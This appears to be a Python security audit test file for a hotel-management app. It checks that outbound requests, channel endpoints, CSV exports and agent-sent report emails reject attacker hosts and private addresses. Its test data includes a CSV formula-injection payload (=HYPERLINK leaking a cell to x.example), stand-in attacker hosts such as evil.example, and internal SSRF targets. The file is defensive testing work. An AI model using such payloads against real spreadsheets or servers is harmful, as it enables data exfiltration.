# Copyright (c) 2026, HeyKoala and contributors
# For license information, please see license.txt

"""Security audit run 1, outbound leads: where the server sends data
(Connect hub, channel endpoints, webhooks, report emails) and what it
writes into CSV files staff open."""

from __future__ import annotations

from unittest.mock import MagicMock, patch

import frappe
import requests

from kamra import channel_manager as cm
from kamra import custom_reports as cr
from kamra import webhooks as wh
from kamra.connect import client
from kamra.tests.audit_fixtures import (
	PROP_A,
	AuditTestCase,
	d,
	ensure_user,
	make_property,
	make_reservation,
	make_room,
	make_room_type,
)

HOTEL_ADMIN = "ut.sec.hoteladmin@test.local"
REVENUE = "ut.sec.revenue@test.local"
STAFF = "ut.sec.staff@test.local"


class OutboundTestCase(AuditTestCase):
	properties = (PROP_A,)

	def setUp(self):
		super().setUp()
		# the private-address block is what these tests exercise
		self._stack.enter_context(patch("kamra.webhooks._allow_private", return_value=False))

	def test_only_it_can_repoint_the_connect_hub(self):
		ensure_user(HOTEL_ADMIN, ["Hotel Admin"])
		before = frappe.db.get_single_value(client.SETTINGS, "hub_url")
		with patch("kamra.webhooks.safe_post") as post:
			frappe.set_user(HOTEL_ADMIN)  # nosemgrep: frappe-setuser -- test persona
			with self.assertRaises(frappe.PermissionError):
				client.link("ck_x", hub_url="https://evil.example")
			frappe.set_user("Administrator")  # nosemgrep: frappe-setuser -- test persona
			with self.assertRaises(frappe.ValidationError):  # IT still can't go internal
				client.link("ck_x", hub_url="https://10.0.0.5")
		post.assert_not_called()
		self.assertEqual(frappe.db.get_single_value(client.SETTINGS, "hub_url"), before)

	def test_channel_endpoint_needs_configure_and_a_public_host(self):
		make_property(PROP_A)
		ensure_user(REVENUE, ["Revenue Manager"])
		conn = frappe.get_doc({"doctype": "Channel Manager Connection", "property": PROP_A,
			"provider": "STAAH", "active": 0, "external_property_id": "ut-sec"}).insert(ignore_permissions=True)
		conn.endpoint = "https://127.0.0.1/x"
		with self.assertRaises(frappe.ValidationError):
			conn.save(ignore_permissions=True)
		frappe.set_user(REVENUE)  # nosemgrep: frappe-setuser -- test persona
		mine = frappe.get_doc("Channel Manager Connection", conn.name)
		mine.endpoint = "https://evil.example/ari"
		with self.assertRaises(frappe.PermissionError):
			mine.save()

	def test_ota_booking_id_is_a_literal_not_a_like_pattern(self):
		make_property(PROP_A)
		rt = make_room_type(PROP_A)
		tag = frappe.generate_hash(length=6).upper()
		for i, ref in enumerate((f"A{tag}-1", f"B{tag}-2", f"AX{tag}-1")):
			make_room(PROP_A, rt, f"S0{i}")
			make_reservation(PROP_A, rt, d(30), d(31), ota_ref=ref)
		found = lambda b: {r.ota_ref for r in cm._reservations_for_booking(PROP_A, b)}  # noqa: E731
		self.assertEqual(found("%"), set())
		self.assertEqual(found(f"A_{tag}"), set())
		self.assertEqual(found(f"A{tag}"), {f"A{tag}-1"})

	def test_connect_that_lands_on_a_private_address_is_refused(self):
		# DNS said public; the socket the connect really opened is internal
		sock = MagicMock()
		sock.getpeername.return_value = ("10.0.0.5", 443)
		with patch("urllib3.util.connection.create_connection", return_value=sock), \
				self.assertRaises(requests.ConnectionError):
			wh.safe_post("https://hooks.example.com/kamra", data=b"{}", timeout=5)
		sock.close.assert_called()
		sock.sendall.assert_not_called()

	def test_csv_cells_cannot_start_a_formula(self):
		out = cr._to_csv({"columns": [{"id": "g", "label": "Guest"}], "rows": [
			{"g": '=HYPERLINK("https://x.example/?"&B3,"Open")'}, {"g": "@SUM(A1)"},
			{"g": "+1"}, {"g": "-2"}, {"g": "\tx"}, {"g": " ＝1+1"}, {"g": "Asha Rao"}, {"g": -5}]})
		cells = out.splitlines()[1:]
		self.assertEqual(cells[0], "\"'=HYPERLINK(\"\"https://x.example/?\"\"&B3,\"\"Open\"\")\"")
		self.assertEqual(cells[1:4], ["'@SUM(A1)", "'+1", "-2"])  # a plain number stays a number
		self.assertEqual(cells[4], "'\tx")
		self.assertEqual(cells[5], "' ＝1+1")
		self.assertEqual(cells[6:], ["Asha Rao", "-5"])

	def test_agent_can_only_email_reports_to_staff(self):
		make_property(PROP_A)
		ensure_user(STAFF, ["Front Desk"])
		meta = {"title": "Arrivals", "from_date": d(0), "to_date": d(0), "property": PROP_A,
		        "row_count": 0, "columns": [], "rows": []}
		self._stack.enter_context(patch("kamra.custom_reports.run_custom_report",
		                                return_value=meta))
		send = self._stack.enter_context(patch("frappe.sendmail"))
		frappe.flags.kamra_agent_call = "Chat"
		self.addCleanup(setattr, frappe.flags, "kamra_agent_call", None)
		with self.assertRaises(frappe.PermissionError):
			cr.email_custom_report(PROP_A, f"{STAFF}, attacker@evil.example")
		send.assert_not_called()
		cr.email_custom_report(PROP_A, STAFF)
		self.assertEqual(send.call_args.kwargs["recipients"], [STAFF])
